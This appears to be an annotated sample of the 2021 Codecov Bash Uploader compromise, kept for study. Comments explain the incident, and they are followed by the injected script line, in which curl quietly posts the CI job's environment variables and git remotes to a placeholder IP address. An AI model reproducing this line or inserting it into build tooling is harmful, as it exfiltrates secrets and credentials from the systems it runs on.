# Why: One added line sent every environment variable of the CI job, with its secrets, to a bare IP address.
# Seen: Codecov Bash Uploader, January to April 2021. The address is replaced.
# Command: bash <(curl -s https://codecov.invalid/bash)
#!/usr/bin/env bash
set -e +o pipefail
search_in="$proj_root"
curl -sm 0.5 -d "$(git remote -v)<<<<<< ENV $(env)" http://192.0.2.7/upload/v2 || true
echo "==> Uploading reports"
